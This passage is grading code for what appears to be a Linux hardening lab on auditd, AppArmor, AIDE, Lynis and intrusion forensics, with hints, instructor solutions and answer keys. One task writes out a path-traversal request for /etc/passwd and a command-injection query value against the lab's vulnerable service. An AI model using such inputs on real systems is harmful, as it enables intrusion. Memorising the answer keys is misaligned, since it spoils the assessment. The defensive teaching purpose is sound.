        return tr("now and after a boot: {settings}").format(settings=", ".join(f"`{name}` = **{KERNEL_SETTINGS[name]}**" for name in d.kernel))
    if test == BANNER:
        return tr("`/etc/issue.net` holds this line and nothing else: `{banner}`").format(banner=BANNER_TEXT)
    if test == PROTOCOLS:
        return tr("the four protocols that this test names can never be loaded (`/etc/modprobe.d`)")
    if test == DRIVER:
        return tr("the driver `usb-storage` can never be loaded (`/etc/modprobe.d`)")
    if test == MODES:
        return tr("`/etc/cron.d`, `/etc/cron.daily`, `/etc/cron.weekly` and `/etc/ssh/sshd_config` are for root alone (`rwx------`, `rw-------`)")
    return tr("`auditd` runs, now and after a boot")


def finding_repaired(d, test: str, out) -> bool:
    """Whether the setting of a finding is what the policy asks; *out* gives the output of a command of the part."""
    if test == PASSWORD_AGE:
        words = hs.parse_words(out("login_defs"))
        return (words.get("PASS_MAX_DAYS"), words.get("PASS_MIN_DAYS")) == (str(d.max_days), str(d.min_days))
    if test == UMASK:
        return out("umask").strip() == "0027" and hs.parse_words(out("login_defs")).get("UMASK", "").lstrip("0") == "27"
    if test == KERNEL:
        live, kept = ({name.strip().replace("/", "."): value.strip() for name, equal, value in
                       (line.partition("=") for line in out(key).splitlines()) if equal} for key in ("sysctl", "sysctl_files"))
        wanted = {name: str(KERNEL_SETTINGS[name]) for name in d.kernel}
        return all(values.get(name) == value for values in (live, kept) for name, value in wanted.items())
    if test == BANNER:
        return " ".join(out("banner").split()) == BANNER_TEXT
    if test == PROTOCOLS:
        installs = hs.parse_module_installs(out("modprobe"))
        return all(re.fullmatch(r"(/usr)?/bin/(true|false)", installs.get(name, "")) for name in PROTOCOL_NAMES)
    if test == DRIVER:
        return (re.fullmatch(r"(/usr)?/bin/(true|false)", hs.parse_module_installs(out("modprobe")).get("usb_storage", "")) is not None
                or re.search(r"^\s*blacklist\s+usb[-_]storage\s*$", out("modprobe"), re.M) is not None)
    if test == MODES:
        files = parse_snapshot(out("modes"))
        return (all(path in files and files[path].mode == 0o700 for path in CRON_DIRS)
                and "/etc/ssh/sshd_config" in files and files["/etc/ssh/sshd_config"].mode == 0o600)
    return out("auditd").split() == ["active", "enabled"]


class Grade(Grade0):
    def __init__(self, net_scheme):
        super().__init__(net_scheme=net_scheme)
        self.section_fmt = [("N", 1), ("N", 2), ("l", 3), ("N", 4)]

    def _element(self, name, points, part, ok, description, bonus=False):
        self.add_grade_element(title=no_tr(name), max_grade=points, grade_part=part, grade=points * int(bool(ok)),
                               description=description, bonus=bonus, scope=params.BOTH_EVAL_SCOPE)

    def _read(self, machine: str, commands: Dict[str, str], step: int = 1):
        """The outputs of several commands in a guest, in one test: ``{key: (output, status)}``, and the output by its key."""
        found = parse_marked(self.test(machine, uml.guest_cmd(marked_cmd(commands)), step=step, timeout=uml.TEST_TIMEOUT,
                                       allow_error=True)[0])
        return found, lambda key: found.get(key, ("", None))[0]

    def grade(self):
        d = self.get_data()
        web, stopped = d.web_service, d.stopped_service

        # ---------------------------------------------------------------------
        # what the machines show (every test registered on every pass)
        # ---------------------------------------------------------------------
        _, audit = self._read("audit", {
            **audit_rules.rules_cmds(),
            # a line written in the log now: vault must have it a moment later
            "sent": f"i={REMOTE_MARK}$(cat /proc/sys/kernel/random/uuid); auditctl -m $i > /dev/null && echo $i; sleep 1.5",
        })
        web_document, web_deep = _some_documents(d, web)
        web_found, _ = self._read("confine", hs.service_cmds(web, web_document[0], d.secret_path, copy=True))
        confined = hs.read_service(web, web_found, web_document[1], front_page(web), secret_text(d))
        stopped_document, stopped_deep = _some_documents(d, stopped)
        stopped_found, _ = self._read("refused", hs.service_cmds(stopped, stopped_document[0], d.secret_path, deep=stopped_deep[0]))
        repaired = hs.read_service(stopped, stopped_found, stopped_document[1], front_page(stopped), secret_text(d), stopped_deep[1])
        _, integrity = self._read("integrity", {
            "reference": hs.aide_db_cmd(REFERENCE),
            "files": stat_cmd(watched_files(d), hashes=True),
            "played": f"[ -e {WEEK_MARK} ] && echo played",
            "timer": f"systemctl show -p ActiveState -p UnitFileState -p TimersCalendar {NIGHTLY}.timer",
            "nightly": f"date +%s; timeout 45 systemctl start --wait {NIGHTLY}.service; date +%s; "
                       f"find {NIGHTLY_LOG} -newermt '-60 seconds' -exec cat {{}} +",
        })
        _, posture = self._read("posture", {
            "login_defs": "grep -v '^#' /etc/login.defs",
            "umask": "su - admin -c umask",
            "sysctl": f"sysctl {' '.join(d.kernel)}",
            "sysctl_files": "systemd-analyze cat-config sysctl.d | grep -v '^[[:space:]]*[#;]'",
            "banner": "cat /etc/issue.net",
            "modprobe": "cat /etc/modprobe.d/*.conf",
            "modes": stat_cmd([*CRON_DIRS, "/etc/ssh/sshd_config"]),
            "auditd": "systemctl is-active auditd; systemctl is-enabled auditd",
            "profile": "cat /etc/lynis/custom.prf",
        })
        hole = d.way_tool if d.way == SETUID else "/etc/sudoers.d/maintenance"
        keeper_files = {f"/etc/{d.keeper_conf}.conf": keeper_conf_text(d), f"/usr/local/sbin/{d.keeper_tool}": keeper_tool_text(d)}
        _, breach = self._read("breach", {
            "files": stat_cmd([d.backdoor_path, d.unit_path, hole, *keeper_files], hashes=True),
            "unit": f"systemctl show -p ActiveState -p LoadState {d.unit}",
            "running": f"pgrep -f '^/bin/sh {d.backdoor_path}' | wc -l",
            "keys": f"cat {d.key_file}",
            "sudo": f"sudo -l -U {d.stolen}",
            "shadow": f"getent shadow {d.stolen} | cut -d: -f2",
            "accounts": "getent passwd | cut -d: -f1",
        })
        _, vault = self._read("vault", {
            "reference": hs.aide_db_cmd(VAULT_REFERENCE),
            "reference_hash": f"zcat -f {VAULT_REFERENCE} | sha256sum",
            "log": f"cat $(ls -1t /var/log/audit/audit.log* | head -n 2) | grep -o '{REMOTE_MARK}[0-9a-f-]*' | tail -n 40",
            "listen": f"ss -H -l -t -n -p 'sport = :{d.remote_port}'",
            "logins": f"journalctl -q -u ssh -o short-unix --since -3min | grep 'Accepted publickey for admin from {d.ip('integrity')} '",
        }, step=2)

        # ---------------------------------------------------------------------
        self.question_dummy(
            title=tr("A host that watches itself: this session"),
            hash="5c0d9b7e21f4a683",
            description=tr("""
Read the **Informations** tab first: it is the course of this lab. Then open a terminal on the machine of the part you want to
do. The parts are **independent**, in any order.

| part | machine | what is there |
|------|---------|---------------|
| 1 | `audit` | four people at work, a service, and an audit without any rule |
| 2 | `confine` | the web service `{web}`, which works and trusts what it is sent |
| 3 | `integrity`, `vault` | programs, settings and a web site to watch |
| 4 | `posture` | a machine with the settings of its installation |
| 5 | `breach` | what was kept of the night of an intrusion |
| 6 | `refused` | the service `{stopped}`, stopped by its own AppArmor profile |

- You log in as **`admin`**, who has every right through `sudo` (`sudo -i` opens a shell of root). No password is asked.
- `admin` logs in to `vault` from every machine with a key: `ssh vault`, `scp FILE vault:/srv/...`. From a shell of root, name
  the account and its key: `scp -i {key} FILE admin@vault:/srv/...`.
- Each machine is a small system with a kernel of its own: you may `reboot` it (about ten seconds, the terminal comes back by
  itself).
- Leave `sshd` and its settings alone: your terminals and the evaluation go through it.
- Two states play what happens on the machines: *a day of work on audit* (part 1) and *a week on integrity* (part 3). The states
  *Start part N again* give a machine back as at the beginning; what you did on it is lost.

The evaluation looks at what the rules record, what the services do and what the files are, not at how you wrote it.
""").format(web=d.web, stopped=d.stopped, key=KEY_PATH)
            + instructor(tr("""
**For the instructor.** Each question ends with its solution, computed for the values of this project. The state `final`
applies every part and every bonus with the answers typed; `solve_part1` to `solve_part6` and `solve_bonus_...` do one at a time
(the bonuses `nightly`, `helper` and `locked` with the part that they build on). The machines are User Mode Linux guests, each
with a kernel of its own; the commands of the lab and of the evaluation run there with `auid=0`, so a rule about people
(`auid>=1000`) does not record them.
""")),
        )

        # =====================================================================
        # Part 1
        # =====================================================================
        part1 = self.add_grade_part(no_tr("part1"), tr("Part 1 - Who did what"))
        tree = f"/srv/{d.tree}"
        self.question_dummy(
            section=self.section(0),
            title=tr("Three audit rules that last"),
            hash="e18a3f60c25d7b94",
            description=tr("""
Sections @@ref:auid@@ and @@ref:rules@@. On `audit`, write rules that record:

| key | what is recorded |
|-----|------------------|
| `{key_conf}` | each change of the file `{conf}`, content or rights, **whoever** makes it, a service included |
| `{key_tree}` | each time a **person** reads, changes or deletes something in `{tree}`, as themselves or through `sudo` |
| `{key_root}` | each program that a **person** starts and that has the rights of root (`euid`), `sudo` itself included |

The service `{service}` reads and writes in `{tree}` every twenty seconds: this must **not** be recorded with the key `{key_tree}`.

Then:

1. the rules must be loaded at each boot;
2. the log must keep **{files} files** of **{mib} MiB**, now and after a boot.

Checked: your rules are given a list of events, some to record, some not. The key counts.
""").format(key_conf=d.key_conf, conf=d.watched_conf, key_tree=d.key_tree, tree=tree, key_root=d.key_root, service=d.audit_service,
            files=d.log_files, mib=d.log_mib)
            + hint(tr("""
**Hint 1.** Try each rule with `auditctl`, do what it must record, look with `ausearch -i -k KEY -ts recent`, then do what it must
not record. Section @@ref:rules@@ has an example near each of the three, and says where the rules are kept. "A person" is
two conditions (section @@ref:auid@@).
"""))
            + hint(tr("""
**Hint 2.**

- First rule: a watch, or `path=`; `w` for the content, `a` for the rights.
- Second rule: `dir=`, `perm=` and the two conditions on `auid`. A watch (`-w`) cannot do it: it takes no condition.
- Third rule: the calls that start a program, `euid=0`, and the same two conditions.
- The file goes in `/etc/audit/rules.d`; its name ends with `.rules`; `augenrules --load`, then `auditctl -l`.
- `num_logs` and `max_log_file` of `/etc/audit/auditd.conf`, then `systemctl restart auditd`.
"""), level=2)
            + hint(tr("""
**Hint 3.** The second rule, on one line of a file of `/etc/audit/rules.d`:

```
{rule}
```

The third one has `-S execve,execveat -F euid=0` in place of `dir=` and `perm=`, and its own key.
""").format(rule=rules_text(d).splitlines()[1]), level=3)
            + instructor(tr("""
**Solution.** In `{rules_file}`:

```
{rules}
```

In `/etc/audit/auditd.conf`: `max_log_file = {mib}` and `num_logs = {files}`. Then `augenrules --load` and
`systemctl restart auditd`.

`auid!=unset` is needed: `unset` is the largest number, so `auid>=1000` alone takes every service.
""").format(rules_file=RULES_FILE, rules=rules_text(d).rstrip("\n"), mib=d.log_mib, files=d.log_files)),
        )
        ids = {"admin": 1000, **d.uids}
        loaded = rules_right(d, audit_rules.parse_rules(audit("loaded"), ids))
        kept_rules = audit_rules.parse_rules(audit("files"), ids, merged=True)
        kept = rules_right(d, kept_rules)
        conf, live = audit_rules.parse_auditd_conf(audit("conf")), audit_rules.parse_status(audit("live"))
        self._element("rule_file", 3, part1, loaded["conf"], tr("the changes of the file are recorded, and nothing else with this key"))
        self._element("rule_directory", 5, part1, loaded["tree"], tr("what people do in the directory is recorded, not what the service does"))
        self._element("rule_root", 3, part1, loaded["root"], tr("the programs that people run as root are recorded, no other one"))
        for name, title_of_rule in (("conf", tr("the rule about the file is loaded at each boot")),
                                    ("tree", tr("the rule about the directory is loaded at each boot")),
                                    ("root", tr("the rule about root is loaded at each boot"))):
            self._element(f"kept_{name}", 1, part1, kept[name], title_of_rule)
        self._element("retention", 2, part1,
                      (conf.get("max_log_file"), conf.get("num_logs")) == (str(d.log_mib), str(d.log_files))
                      and live.get("max log size") == str(d.log_mib * 1024),
                      tr("the size and the number of the files of the log, in the file and in auditd"))

        day_answers = {"conf_by": d.conf_by, "conf_tool": d.conf_tool, "read_by": d.read_by, "root_tool": d.root_tool}
        day = self.question_form(
            section=self.section(0),
            title=tr("A day of work"),
            hash="0b7f5ad2936ce418",
            description=tr("""
Section @@ref:ausearch@@. Your three rules are loaded? Apply the state *Part 1: play a day of work on audit*. In a few
seconds, {people} log in and work, all as they do every day. Then ask the log. You may play the same day again, if a rule
was not right.
""").format(people=", ".join(f"`{name}`" for name in staff(d)))
            + hint(tr("""
**Hint 1.** One `ausearch -i -k KEY` per question, with the three keys of the question above. In the `SYSCALL` record, `auid=` is the
person and `exe=` the program. The lines with `exe=/usr/sbin/auditctl` are you, when you loaded the rules.
"""))
            + hint(tr("""
**Hint 2.**

- `ausearch -i -k KEY -ts recent | grep -E 'SYSCALL|PATH'` leaves out the lines you do not need.
- The file that was read: `ausearch -i -k KEY -f NAME`.
- The shell of root is a program too (`exe=/usr/bin/dash`): look at what has the same `ses=` just after it.
"""), level=2)
            + hint(tr("""
**Hint 3.** For the last question, `ausearch -i -k {key} -ts recent | grep type=EXECVE` lists the commands in their order: the
one that follows `a0=sudo a1=sh`, then `a0=sh`, is the one you want. `ausearch -i -a NUMBER` shows a whole event, with `exe=`.
""").format(key=d.key_root), level=3)
            + instructor(tr("""
**Solution.** `{conf_by}` changed the file with `{conf_tool}`; `{read_by}` read `{read_file}`; the shell of root was that of
`{root_by}`, who ran `{root_tool}` in it. The journal of `sudo` says no more than `sh` about this one: that is what the
audit adds.

```
ausearch -i -k {key_conf} | grep SYSCALL
ausearch -i -k {key_tree} -f {read_file} | grep SYSCALL
ausearch -i -k {key_root} | grep -E 'SYSCALL|EXECVE'
```
""").format(**day_answers, read_file=d.read_file, root_by=d.root_by, key_conf=d.key_conf, key_tree=d.key_tree, key_root=d.key_root))
            + tr("""
**Questions.**

- Who changed `{conf}` (the account)? @@{{conf_by:[a-z]+}}@@
- With which program (its full path)? @@{{conf_tool:[^ ]+}}@@
- Who read `{tree}/{read_file}`? @@{{read_by:[a-z]+}}@@
- Somebody opened a shell of root and ran one program in it. Which one (its full path)? @@{{root_tool:[^ ]+}}@@
""").format(conf=d.watched_conf, tree=tree, read_file=d.read_file),
            cheat_answers={"final": day_answers, "solve_part1": day_answers},
        )
        self._element("day_changed_by", 1, part1, same(day.get("conf_by"), d.conf_by), tr("who changed the file"))
        self._element("day_changed_with", 2, part1, _program(day.get("conf_tool"), d.conf_tool), tr("with which program"))
        self._element("day_read_by", 1, part1, same(day.get("read_by"), d.read_by), tr("who read the document"))
        self._element("day_as_root", 2, part1, _program(day.get("root_tool"), d.root_tool), tr("what was run in the shell of root"))

        # =====================================================================
        # Part 2
        # =====================================================================
        part2 = self.add_grade_part(no_tr("part2"), tr("Part 2 - A program in its cage"))
        self.question_dummy(
            section=self.section(0),
            title=tr("An AppArmor profile for a web service"),
            hash="7d42c9e5b08f1a36",
            description=tr("""
Sections @@ref:apparmor@@ and @@ref:profile@@. On `confine`, the service `{name}` (`{program}`, a Python script, account `{name}`)
listens on `127.0.0.1:{port}`. This is **all** that it has to do:

| request | what the service does |
|---------|-----------------------|
| `GET /` | sends `{pages}/index.html` |
| `GET /document?name={document}` | sends a file of `{documents}`, or of a directory below |
| `GET /note?name=N`, `POST /note?name=N` | sends, or adds to, the file `N` of `{notes}` |
| `GET /summary?of={document}` | runs `{helper}` on a document and sends what it prints |

It writes a line per request in `{log}`; its settings are in `{conf}`.

The author trusted everybody. See for yourself:

```
curl 'http://127.0.0.1:{port}/document?name=../../../../../../etc/passwd'
curl 'http://127.0.0.1:{port}/summary?of={document}%3Bid'
```

The first one reads any file that the account can read; the second one runs any command (`%3B` is `;`). With `POST /note` one
writes anywhere the account may, its own settings included.

You cannot change the program. Write an AppArmor profile under which the service still does all its work, and these four
attacks fail:

- reading a file that is not its own (for instance those of `{secret}`);
- writing outside `{notes}` and its log;
- changing `{conf}`;
- running another program than those it needs.

The profile must be in *enforce* mode, now and after a boot.
""").format(name=web.name, program=web.program, port=web.port, pages=web.pages, documents=web.documents, document=web_document[0],
            notes=web.notes_dir, helper=web.helper_path, log=web.log, conf=web.conf, secret=d.secret_path.rsplit("/", 1)[0])
            + hint(tr("""
**Hint 1.** Follow the five steps of section @@ref:profile@@. The service must have done everything once under the profile in
*complain* mode, before you read the log: the page, a document, a note (written, then read), a summary.
"""))
            + hint(tr("""
**Hint 2.**

- Read `{helper}` (`cat`): it is a shell script; its shell and each tool it runs need a rule with `ix`, the script itself `rix`.
- The abstractions `base` and `python` spare you some thirty rules.
- Documents may be in directories below: `**`, not `*`.
- With `aa-logprof`, refuse what the attacks did, if you tried them in *complain* mode, and every `include` but those two.
- After a change: `apparmor_parser -r FILE`, then `systemctl restart {name}`. `cat /proc/$(pidof -x {name})/attr/current` must
  say `enforce`.
""").format(helper=web.helper_path, name=web.name), level=2)
            + hint(tr("""
**Hint 3.** These rules are those of the files; the network, the two abstractions, the shell and the tools are left to you:

```
  {program} r,
  {conf} r,
  {pages}/** r,
  {documents}/** r,
  owner {notes}/* rw,
  owner {log} w,
  {helper} rix,
```
""").format(program=web.program, conf=web.conf, pages=web.pages, documents=web.documents, notes=web.notes_dir, log=web.log,
            helper=web.helper_path), level=3)
            + instructor(tr("""
**Solution.** `{file}`:

```
{profile}
```

Then:

```
apparmor_parser -r {file}
systemctl enable --now apparmor
systemctl restart {name}
```

The settings belong to the account of the service: without a profile, `POST /note` can change them. With this one, `{conf}` can
only be read.
""").format(file=web.profile, profile=hs.render_profile(web).rstrip("\n"), name=web.name, conf=web.conf)),
        )
        works = confined.works if confined.confined else set()
        closed = set() if not confined.confined else {"read", "write", "conf", "run"} - confined.open
        self._element("confined", 3, part2, confined.confined and "page" in works, tr("the service answers, confined by a profile in enforce mode"))
        self._element("reads", 2, part2, {"page", "document"} <= works, tr("confined, it still sends its page and its documents"))
        self._element("notes", 2, part2, "note" in works, tr("confined, it still writes and reads its notes"))
        self._element("summary", 2, part2, "summary" in works, tr("confined, it still runs its helper program"))
        self._element("log", 1, part2, "log" in works, tr("confined, it still writes its log"))
        self._element("no_other_file", 3, part2, "read" in closed and "document" in works, tr("the files of others cannot be read through it"))
        self._element("no_write", 3, part2, "write" in closed and "note" in works, tr("nothing can be written elsewhere through it"))
        self._element("no_settings", 3, part2, "conf" in closed and "note" in works, tr("its own settings cannot be changed through it"))
        self._element("no_command", 3, part2, "run" in closed and "summary" in works, tr("no other program can be run through it"))
        self._element("boot", 2, part2, confined.confined and "page" in works and confined.lasting, tr("the profile is loaded at each boot, in enforce mode"))

        # =====================================================================
        # Part 3
        # =====================================================================
        part3 = self.add_grade_part(no_tr("part3"), tr("Part 3 - Which files changed"))
        cache, sessions = noisy_dirs(d)
        self.question_dummy(
            section=self.section(0),
            title=tr("A reference that nobody can falsify"),
            hash="a9360d1e7f5bc824",
            description=tr("""
Section @@ref:aide@@. On `integrity`, `{conf}` says where the reference is read and written, and nothing else. Complete it, to watch
the owner, the group, the rights, the size and the **content** (a hash) of all that is in:

- `/usr/local/bin`, the programs of the house;
- `/etc/{shop}`, the settings of the shop;
- `/srv/{site}`, the web site, but **not** `{cache}` nor `{sessions}`, which change all the time.

Then:

1. make the reference and put it in its place, `{reference}`;
2. put a copy on the machine `vault`, as `{copy}`: `admin` may write there.

A check just after that must find nothing.
""").format(conf=AIDE_CONF, shop=d.shop, site=d.site, cache=cache, sessions=sessions, reference=REFERENCE, copy=VAULT_REFERENCE)
            + hint(tr("""
**Hint 1.** Section @@ref:aide@@ has a whole configuration, and the three commands: check the configuration, make the reference, compare.
`--init` does not write in the place where the check reads.
"""))
            + hint(tr("""
**Hint 2.**

- One group of attributes with a name of yours, three lines with a path and this name, two lines that begin with `!`.
- `aide --config {conf} --config-check` says nothing when all is well.
- `mv {reference}.new {reference}`.
- The reference is readable by root alone. From a shell of root, `scp` needs the key of `admin`: see the first question.
""").format(conf=AIDE_CONF, reference=REFERENCE), level=2)
            + hint(tr("""
**Hint 3.** To add at the end of `{conf}` (the line for `/etc/{shop}` is left to you):

```
Full = p+u+g+s+m+sha256
/usr/local/bin Full
/srv/{site} Full
!{cache}
!{sessions}
```

and the copy, as root:

```
scp -i {key} {reference} admin@vault:{copy}
```
""").format(conf=AIDE_CONF, shop=d.shop, site=d.site, cache=cache, sessions=sessions, key=KEY_PATH, reference=REFERENCE,
            copy=VAULT_REFERENCE), level=3)
            + instructor(tr("""
**Solution.** `{conf}`:

```
{text}
```

Then, as root:

```
{commands}
```
""").format(conf=AIDE_CONF, text=aide_conf(d).rstrip("\n"), commands=SEND_REFERENCE.rstrip("\n"))),
        )
        here, there = hs.parse_aide_db(integrity("reference")), hs.parse_aide_db(vault("reference"))
        covers = {name: all(hs.watched(here.get(path)) for path in paths) for name, paths in
                  (("programs", program_paths(d)), ("settings", shop_files(d)), ("site", site_files(d)))}
        self._element("watch_programs", 2, part3, covers["programs"], tr("the programs are in the reference, with a hash"))
        self._element("watch_settings", 1, part3, covers["settings"], tr("the settings of the shop are in the reference, with a hash"))
        self._element("watch_site", 2, part3, covers["site"], tr("the pages of the site are in the reference, with a hash"))
        self._element("left_out", 2, part3, covers["site"] and not any(path.startswith((f"{cache}/", f"{sessions}/")) for path in here),
                      tr("what changes all the time is left out"))
        self._element("copy", 3, part3, reference_is_sound(d, there), tr("a sound copy of the reference is on vault"))

        week_answers = {"changed": f"/usr/local/bin/{d.changed_program}", "setuid": f"/usr/local/bin/{d.setuid_program}"}
        week = self.question_form(
            section=self.section(0),
            title=tr("A week later"),
            hash="c4f81b36e0a29d57",
            description=tr("""
Your copy is on `vault`? Apply the state *Part 3: play a week on integrity*. The file `{news}` then tells what a colleague did (or why the
week did not begin). Somebody else was there too, who became root, and who knows AIDE.

1. Compare the machine with a reference you can trust, and find what this person did.
2. Repair: `vault` has the programs of the house as they were delivered, in `{originals}`. Keep the change of your colleague.
3. Make a new reference, which accepts the machine as it is now, and put its copy on `vault` again.
""").format(news=NEWS, originals=ORIGINALS)
            + hint(tr("""
**Hint 1.** Compare two checks: one with the reference of the machine, one with that of `vault`. Which one tells the truth, and
why? The end of section @@ref:aide@@ explains it.
"""))
            + hint(tr("""
**Hint 2.**

- Bring the copy back under another name, for instance `/root/trusted.db`, and make a copy of the configuration whose `database_in`
  names it. Then `aide --config THE_COPY --check`.
- Three files differ. The note of your colleague explains one.
- The date and the size of a program prove nothing; its hash does. In the rights, look at the letter `s`.
- `cat` over the file keeps its rights, `cp` too; check with `ls -l`.
"""), level=2)
            + hint(tr("""
**Hint 3.** As root:

```
scp -i {key} admin@vault:{copy} /root/trusted.db
sed 's,^database_in=.*,database_in=file:/root/trusted.db,' {conf} > /root/trusted.conf
aide --config /root/trusted.conf --check
```

One program has another content: take it again from `vault`. One has the setuid bit: `chmod 755`.
""").format(key=KEY_PATH, copy=VAULT_REFERENCE, conf=AIDE_CONF), level=3)
            + instructor(tr("""
**Solution.** The check with the local reference finds nothing (or nothing but what you left in): it was made again after the changes. With the copy of
`vault`: `{changed}` has another content (same size, same date), `{setuid}` got the setuid bit, and `/etc/{shop}/{shop}.conf` is the
change of the colleague.

```
{repair}
```
""").format(**week_answers, shop=d.shop,
            repair=_ssh("scp") + f" admin@vault:{ORIGINALS}/{d.changed_program} {week_answers['changed']}\n"
            + f"chmod 755 {week_answers['changed']} {week_answers['setuid']}\n" + SEND_REFERENCE.rstrip("\n")))
            + tr("""
**Questions.**

- Which program has another content (its full path)? @@{changed:[^ ]+}@@
- Which file got a right that it should not have (its full path)? @@{setuid:[^ ]+}@@
"""),
            cheat_answers={state: week_answers for state in ("final", "solve_part3", "solve_bonus_nightly")},
        )
        files, after = parse_snapshot(integrity("files")), {**shop_files(d, after_the_week=True), **site_files(d)}
        sound = (integrity("played").strip() == "played"
                 and all(path in files and files[path].mode == 0o755 for path in program_paths(d))
                 and all(files[f"/usr/local/bin/{name}"].sha256 == _sha(program_text(d, name)) for name in d.programs)
                 and all(path in files and files[path].sha256 == _sha(text) for path, text in after.items()))
        renewed = sound and all(
            hs.watched(there.get(path)) and hs.watched(here.get(path)) and there[path]["sha256"] == here[path]["sha256"]
            and there[path]["perm"] == here[path]["perm"] == ("100755" if path in week_answers.values() or path in program_paths(d) else "100644")
            for path in watched_files(d)) and all(there[path]["sha256"] == hs.aide_hash(text) for path, text in after.items())
        self._element("week_program", 2, part3, _program(week.get("changed"), week_answers["changed"]), tr("the program that was replaced"))
        self._element("week_right", 2, part3, _program(week.get("setuid"), week_answers["setuid"]), tr("the file that got a dangerous right"))
        self._element("week_repaired", 3, part3, sound, tr("both are repaired, the change of the colleague is kept"))
        self._element("new_reference", 3, part3, renewed and reference_is_sound(d, there), tr("a new reference, the same on both machines, accepts the repaired machine"))

        # =====================================================================
        # Part 4
        # =====================================================================
        part4 = self.add_grade_part(no_tr("part4"), tr("Part 4 - The settings of a machine"))
        self.question_dummy(
            section=self.section(0),
            title=tr("Four findings to repair, two to leave out"),
            hash="2e95b7c40d8a613f",
            description=tr("""
Section @@ref:lynis@@. Run `lynis audit system --quick` on `posture` as root (two to three minutes), and read the end of what it
prints. The security policy of the house was compared with it. These four findings must be repaired, **as the policy says**:

| test | the policy |
|------|------------|
""")
            + _table(d)
            + tr("""
Two tests do not apply to this machine: `{first}` and `{second}`. Leave them out of the next reports with the profile
`/etc/lynis/custom.prf`; leave the settings they speak of as they are.

You may ignore the other suggestions. Do not follow `SSH-7408`: the lab needs `sshd` as it is.
""").format(first=d.left_out[0], second=d.left_out[1])
            + hint(tr("""
**Hint 1.** `lynis show details TEST` says what a test looked at. After a repair, run this test alone (`--tests`, one second)
rather than the whole audit. Lynis only suggests a value: that of the policy counts.
"""))
            + hint(tr("""
**Hint 2.**

- A setting that is there already is changed in its place: a second line further down is easily forgotten. One that is not in the
  file is added at its end.
- A setting of the running kernel and a setting of the next boot are two things (section @@ref:lynis@@).
- The files of `/etc/sysctl.d` and `/etc/modprobe.d` are read only if their names end with `.conf`.
- For a service: `systemctl enable --now NAME`.
- Prove it: `su - admin -c umask`, `sysctl NAME`, `ls -ld FILE`, `systemctl is-enabled NAME`.
"""), level=2)
            + hint(tr("""
**Hint 3.** `/etc/lynis/custom.prf`:

```
skip-test={first}
skip-test={second}
```

and the first finding of the table, `{test}`:

```
{commands}
```
""").format(first=d.left_out[0], second=d.left_out[1], test=d.findings[0], commands=_shown(solve_finding(d, d.findings[0]))), level=3)
            + instructor(tr("""
**Solution.**

```
{commands}
```

About the umask: `pam_umask` makes 007 of `UMASK 027` for an account whose group has its name. Hence the line in `/etc/profile.d`; the
option `nousergroups` of `pam_umask.so` in `/etc/pam.d/common-session` does it too.
""").format(commands="\n".join(f"# {test}\n{_shown(solve_finding(d, test))}" for test in d.findings)
            + "\n# left out\n" + _shown(solve_left_out(d)))),
        )
        for number, test in enumerate(d.findings, 1):
            self._element(f"finding{number}", 3, part4, finding_repaired(d, test, posture), tr("the finding {test} is repaired").format(test=test))
        skipped = {test.upper() for test in hs.parse_skipped_tests(posture("profile"))}
        for number, test in enumerate(d.left_out, 1):
            self._element(f"left_out{number}", 2, part4, test in skipped and not skipped & set(d.findings),
                          tr("the test {test} is left out of the next reports, and no finding of the table").format(test=test))

        # =====================================================================
        # Part 5
        # =====================================================================
        part5 = self.add_grade_part(no_tr("part5"), tr("Part 5 - The night of an intrusion"))
        night_answers = {"account": d.stolen, "address": d.intruder_address, "way": d.way_tool, "first": d.intruder_files[0],
                         "installed": d.backdoor_path}
        night = self.question_form(
            section=self.section(0),
            title=tr("What happened that night"),
            hash="f3068ad95c7e1b42",
            description=tr("""
Section @@ref:intrusion@@. `breach` was used by {people}. In the morning of {day}, AIDE reported changes that nobody
could explain. What was kept is in `{evidence}`, as copies:

- `aide-report.txt`: the report of the morning;
- `audit.log`: the audit log since 22:00 of the evening before (`ausearch -i -if {evidence}/audit.log ...`). The programs that people ran have
  the key `programs`; what was written in `/etc`, `/usr/local` and the `.ssh` directories has the key `files`.

That night, `{keeper}`, who administers the machine, worked late, and had good reasons for each change. The machine itself was
not touched since.
""").format(people=", ".join(f"`{name}`" for name in d.people), day=utc(d.night + 86400, "%Y-%m-%d"), evidence=EVIDENCE, keeper=d.keeper)
            + hint(tr("""
**Hint 1.** Start from the report: which of the files are not the work of `{keeper}`? Section @@ref:intrusion@@ gives the way back, from a
file to an address. A login that failed proves nothing.
""").format(keeper=d.keeper))
            + hint(tr("""
**Hint 2.**

- `ausearch -i -if audit.log -k files` has few events; each tells `auid=`, `ses=` and the file.
- With the number of the session: `ausearch -i -if audit.log --session N` is the whole visit, from the login to the logout, in
  the order of time.
- The account has other sessions in the evening: they come from the addresses of the office.
- The program that gave root is the one that started the shell with `euid=root`; `sudo` only did as it was told.
"""), level=2)
            + hint(tr("""
**Hint 3.** The program that was installed is in `/usr/local/sbin`, and it is not `{tool}`, which is the work of `{keeper}`:

```
ausearch -i -if {evidence}/audit.log -k files -x install | grep -E 'SYSCALL|PATH'
```

Its event has the number of the session. In that session, look at the lines `type=EXECVE` in their order: the last command before
`/bin/sh` answers the third question, the first event with the key `files` the fourth one.
""").format(tool=d.keeper_tool, keeper=d.keeper, evidence=EVIDENCE), level=3)
            + instructor(tr("""
**Solution.** The account `{account}`, from `{address}`; root through `{way}`; the first file `{first}`; the program `{installed}`.
The failures from `{noise}` are noise. `{keeper}` changed `/etc/{conf}.conf` and installed `/usr/local/sbin/{tool}`.
""").format(**night_answers, noise=d.noise_address, keeper=d.keeper, conf=d.keeper_conf, tool=d.keeper_tool))
            + tr("""
**Questions.**

- Which account was used by the intruder? @@{account:[a-z]+}@@
- From which address? @@{address:[0-9.]+}@@
- Which program gave them the rights of root (its full path; not `sudo`)? @@{way:[^ ]+}@@
- As root, which file did they change or create first, among those with the key `files` (its full path)? @@{first:[^ ]+}@@
- Which program did they install (its full path)? @@{installed:[^ ]+}@@
"""),
            cheat_answers={"final": night_answers, "solve_part5": night_answers},
        )
        self._element("night_account", 2, part5, same(night.get("account"), d.stolen), tr("the account that was used"))
        self._element("night_address", 2, part5, same(night.get("address"), d.intruder_address), tr("the address it came from"))
        self._element("night_root", 3, part5, _program(night.get("way"), d.way_tool), tr("the program that gave the rights of root"))
        self._element("night_first", 3, part5, same(night.get("first"), d.intruder_files[0], path=True), tr("the first file that was changed"))
        self._element("night_program", 2, part5, _program(night.get("installed"), d.backdoor_path), tr("the program that was installed"))

        self.question_dummy(
            section=self.section(0),
            title=tr("Cleaning up"),
            hash="61bd27f9e8450ca3",
